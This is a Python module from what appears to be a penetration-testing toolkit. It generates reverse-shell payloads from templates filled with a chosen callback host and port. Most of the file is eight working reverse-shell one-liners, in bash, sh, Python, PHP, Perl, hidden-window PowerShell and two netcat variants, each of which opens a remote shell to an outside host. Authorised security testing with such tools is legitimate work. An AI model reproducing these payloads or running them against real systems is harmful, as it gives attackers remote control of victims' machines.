"""revshell template generator - pure Python template substitution.

No subprocess at the network layer. The wrapper goes through ScanRunner
with a `true` subprocess so the Scan-row lifecycle, command preview, and
WS tail all stay on the same code path as the binary tools.
"""
from __future__ import annotations

from dataclasses import dataclass
from typing import Literal

from pentk_core.proxy import ProxyConfig
from pentk_core.validators import validate_lhost, validate_port
from pentk_runner.egress import apply_egress
from pentk_runner.tools.base import Finding

_TEMPLATES: dict[str, str] = {
    "bash":         "bash -i >& /dev/tcp/{lhost}/{lport} 0>&1",
    "sh":           "sh -i 5<> /dev/tcp/{lhost}/{lport} 0>&5 1>&5 2>&5",
    "python":       (
        "python3 -c 'import socket,subprocess,os;"
        "s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);"
        "s.connect((\"{lhost}\",{lport}));"
        "os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);"
        "subprocess.call([\"/bin/sh\",\"-i\"])'"
    ),
    "php":          "php -r '$sock=fsockopen(\"{lhost}\",{lport});exec(\"/bin/sh -i <&3 >&3 2>&3\");'",
    "perl":         (
        "perl -e 'use Socket;$i=\"{lhost}\";$p={lport};"
        "socket(S,PF_INET,SOCK_STREAM,getprotobyname(\"tcp\"));"
        "if(connect(S,sockaddr_in($p,inet_aton($i))))"
        "{{open(STDIN,\">&S\");open(STDOUT,\">&S\");open(STDERR,\">&S\");exec(\"/bin/sh -i\");}};'"
    ),
    "powershell":   (
        "powershell -nop -W hidden -c \""
        "$c=New-Object System.Net.Sockets.TCPClient('{lhost}',{lport});"
        "$s=$c.GetStream();[byte[]]$b=0..65535|%{{0}};"
        "while(($i=$s.Read($b,0,$b.Length)) -ne 0)"
        "{{;$d=(New-Object -TypeName System.Text.ASCIIEncoding).GetString($b,0,$i);"
        "$r=(iex $d 2>&1 | Out-String );"
        "$rb=([text.encoding]::ASCII).GetBytes($r);"
        "$s.Write($rb,0,$rb.Length);$s.Flush()}};$c.Close()\""
    ),
    "ncat-mkfifo":  "rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc {lhost} {lport} >/tmp/f",
    "nc-e":         "nc -e /bin/sh {lhost} {lport}",
}

_VALID_LANGUAGES = frozenset(_TEMPLATES.keys())


@dataclass(frozen=True)
class RevshellArgs:
    language: Literal["bash", "sh", "python", "php", "perl", "powershell", "ncat-mkfifo", "nc-e"]
    lhost: str
    lport: int

    def __post_init__(self) -> None:
        if self.language not in _VALID_LANGUAGES:
            raise ValueError(
                f"language must be one of {sorted(_VALID_LANGUAGES)}; got {self.language!r}"
            )
        validate_lhost(self.lhost)
        validate_port(self.lport)


class RevshellWrapper:
    name = "revshell"

    def build_command(self, args: RevshellArgs, egress: str, proxy: ProxyConfig | None) -> list[str]:
        # revshell is always direct (per Plan 3 design); egress/proxy are accepted to satisfy
        # the ToolWrapper Protocol but intentionally ignored. We run `true` so the runner pipeline
        # still fires and parse_output (called via the Task 4 runner extension) does the real work.
        return apply_egress(["true"], "direct", None)

    def parse_output(self, raw_stdout: str, raw_stderr: str, *, _args: RevshellArgs | None = None) -> list[Finding]:
        if _args is None:
            return []
        template = _TEMPLATES[_args.language]
        payload = template.format(lhost=_args.lhost, lport=_args.lport)
        return [Finding(
            kind="payload_template",
            data={
                "language": _args.language,
                "lhost": _args.lhost,
                "lport": _args.lport,
                "payload": payload,
            },
            # host_address intentionally None: revshell is a generator, not a finding about a host.
            # The lhost in `data` is the callback target, not the *exploited* host.
        )]
